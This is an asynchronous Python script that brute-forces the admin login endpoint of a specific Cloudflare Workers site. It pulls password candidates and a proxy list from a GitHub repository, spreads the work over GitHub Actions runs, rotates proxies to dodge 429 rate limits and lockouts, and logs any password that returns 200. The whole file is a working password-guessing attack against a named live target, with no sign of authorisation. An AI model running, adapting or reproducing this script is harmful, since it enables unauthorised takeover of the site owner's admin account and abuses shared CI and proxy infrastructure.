import asyncio, aiohttp, aiohttp_socks, os, time, sys
from collections import Counter

TGT = 'https://cergif-skins.studentiknn.workers.dev/api/admin/login'
CHUNK = 12000
WINDOW = 900
MAXTRY = 8
DEADLINE = time.time() + 24 * 60

RUN = int(os.environ.get('GITHUB_RUN_NUMBER', '1'))
JOB = int(os.environ.get('GITHUB_JOB_INDEX', os.environ.get('MATRIX_JOB', '0')))
try:
    JOB = int(sys.argv[4])
except Exception:
    pass
START = (RUN - 1) * 20 * CHUNK + JOB * CHUNK

import urllib.request
def fetch(url):
    try:
        return urllib.request.urlopen(url, timeout=60).read().decode('utf-8', 'replace')
    except Exception as e:
        print('fetch fail', url, e, flush=True)
        return ''

RAW = 'https://raw.githubusercontent.com/Greufsik/cgf-brute/main/'
cands = fetch(RAW + 'cands.txt').split('\n')
print('cands', len(cands), 'start', START, 'run', RUN, 'job', JOB, flush=True)
seg = [c.strip() for c in cands[START:START + CHUNK] if c.strip()]
print('seg', len(seg), flush=True)

pool = []
seen = set()
for ln in fetch(RAW + 'proxies.txt').split('\n'):
    p = ln.strip().split('\t')[0].strip()
    if p and ':' in p and p not in seen:
        seen.add(p); pool.append(p)
print('proxies', len(pool), flush=True)

try:
    import urllib.request as u
    print('egress', u.urlopen('https://api.ipify.org', timeout=20).read().decode(), flush=True)
except Exception:
    pass

class B:
    __slots__ = ('tok', 'reset', 'sess')
    def __init__(self):
        self.tok = MAXTRY; self.reset = 0.0; self.sess = None

buckets = {}
for p in pool:
    buckets[p] = B()
buckets['DIRECT'] = B()

stats = Counter()
found = []

def pick():
    now = time.time()
    for k, b in buckets.items():
        if b.tok > 0 and now >= b.reset:
            return k, b
    time.sleep(0.3)
    return None, None

async def ensure(b):
    if b.sess is None:
        if b is buckets['DIRECT']:
            b.sess = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=20))
        else:
            b.sess = aiohttp.ClientSession(connector=aiohttp_socks.ProxyConnector.from_url('http://%s' % k0(b)), timeout=aiohttp.ClientTimeout(total=20))
    return b.sess

def k0(b):
    for k, v in buckets.items():
        if v is b:
            return k
    return 'DIRECT'

async def main():
    qi = 0
    while time.time() < DEADLINE and qi < len(seg):
        k, b = pick()
        if k is None:
            continue
        pw = seg[qi]; qi += 1
        try:
            s = await ensure(b)
            async with s.post(TGT, json={'password': pw}, headers={'User-Agent': 'Mozilla/5.0', 'Content-Type': 'application/json'}) as r:
                await r.text()
                st = r.status
        except Exception as e:
            st = type(e).__name__
        stats[st] += 1
        if st == 200:
            found.append(pw)
            print('*** FOUND ***', pw, flush=True)
            with open('FOUND.txt', 'a') as f:
                f.write(pw + '\n')
        elif st == 429:
            b.tok = 0; b.reset = time.time() + WINDOW
        elif st == 401:
            b.tok -= 1
            if b.tok <= 0:
                b.reset = time.time() + WINDOW
        if qi % 200 == 0:
            print('%ds qi=%d/%d %s' % (int(time.time() % 10000), qi, len(seg), dict(stats)), flush=True)
    print('DONE qi=%d %s found=%s' % (qi, dict(stats), found[:20]), flush=True)

asyncio.run(main())
